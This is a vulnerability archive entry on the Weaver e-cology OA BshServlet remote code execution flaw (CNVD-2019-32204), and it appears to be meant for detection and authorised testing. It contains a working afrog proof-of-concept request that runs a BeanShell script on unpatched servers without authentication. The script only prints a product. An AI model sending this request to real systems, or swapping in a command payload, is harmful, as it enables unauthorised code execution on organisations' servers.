---
title: 'CNVD-2019-32204: 泛微OA E-Cology BshServlet 远程代码执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2019/CNVD-2019-32204.yaml
biupoc_url: https://poc.biu.life/ti/6FSHLWMQE6JEINcaZOcfbgr--1a2Xhwd5Idsr07TL9x2PPDkkPJcSSlSMNYm4LmZKibUxdAdEmLwCBwvGc3FuiRBwgJnr_XUVJx3uByBhzA6wK6wbvpQpj7cH8qyJNZa2w
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-BshServlet-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2019-32204.md
- https://www.cnblogs.com/yyhuni/p/E-cology_CNVD-2019-32204_RCE.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20BshServlet%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2019-32204.html
- https://github.com/myzing00/Vulnerability-analysis/tree/master/0917/weaver-oa/CNVD-2019-32204
- https://blog.csdn.net/2401_88326655/article/details/144825083
- https://www.cnblogs.com/ffx1/p/12653561.html
- https://cn-sec.com/archives/3323354.html
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2019-32204.yaml
- https://s4e.io/tools/fanwei-e-cology-remote-code-execution-cnvd-2019-32204
- http://www.wwlib.cn/index.php/artread/artid/9196.html
---

# CNVD-2019-32204: 泛微OA E-Cology BshServlet 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6FSHLWMQE6JEINcaZOcfbgr--1a2Xhwd5Idsr07TL9x2PPDkkPJcSSlSMNYm4LmZKibUxdAdEmLwCBwvGc3FuiRBwgJnr_XUVJx3uByBhzA6wK6wbvpQpj7cH8qyJNZa2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

2019年9月17日泛微OA官方更新了一个远程代码执行漏洞补丁, 泛微e-cology OA系统的Java Beanshell接口可被未授权访问, 攻击者调用该Beanshell接口, 可构造特定的HTTP请求绕过泛微本身一些安全限制从而达成远程命令执行, 漏洞等级严重app="泛微-协同办公OA"

## PoC

```yaml
id: CNVD-2019-32204

info:
  name: 泛微OA E-Cology BshServlet 远程代码执行漏洞
  author: l1nk3r
  severity: critical
  verified: false
  description: |
    2019年9月17日泛微OA官方更新了一个远程代码执行漏洞补丁, 泛微e-cology OA系统的Java Beanshell接口可被未授权访问, 攻击者调用该Beanshell接口, 可构造特定的HTTP请求绕过泛微本身一些安全限制从而达成远程命令执行, 漏洞等级严重
    app="泛微-协同办公OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20BshServlet%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2019-32204.html
  tags: cnvd,cnvd2019,ecology,fanwei,oa,rce
  created: 2020/09/11

set:
  r1: randomInt(40000, 44800)
  r2: randomInt(40000, 44800)
rules:
  r0:
    request:
      method: POST
      path: /weaver/bsh.servlet.BshServlet
      body: bsh.script=print%28{{r1}}*{{r2}}%29&bsh.servlet.captureOutErr=true&bsh.servlet.output=raw
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2019-32204-泛微oa-e-cology-bshservlet-远程代码执行漏洞.yaml`](../../pocs/2025/2025_cnvd-2019-32204-泛微oa-e-cology-bshservlet-远程代码执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2019/CNVD-2019-32204.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-BshServlet-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2019-32204.md
- https://www.cnblogs.com/yyhuni/p/E-cology_CNVD-2019-32204_RCE.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20BshServlet%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CNVD-2019-32204.html
- https://github.com/myzing00/Vulnerability-analysis/tree/master/0917/weaver-oa/CNVD-2019-32204
- https://blog.csdn.net/2401_88326655/article/details/144825083
- https://www.cnblogs.com/ffx1/p/12653561.html
- https://cn-sec.com/archives/3323354.html
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2019-32204.yaml
- https://s4e.io/tools/fanwei-e-cology-remote-code-execution-cnvd-2019-32204
- http://www.wwlib.cn/index.php/artread/artid/9196.html
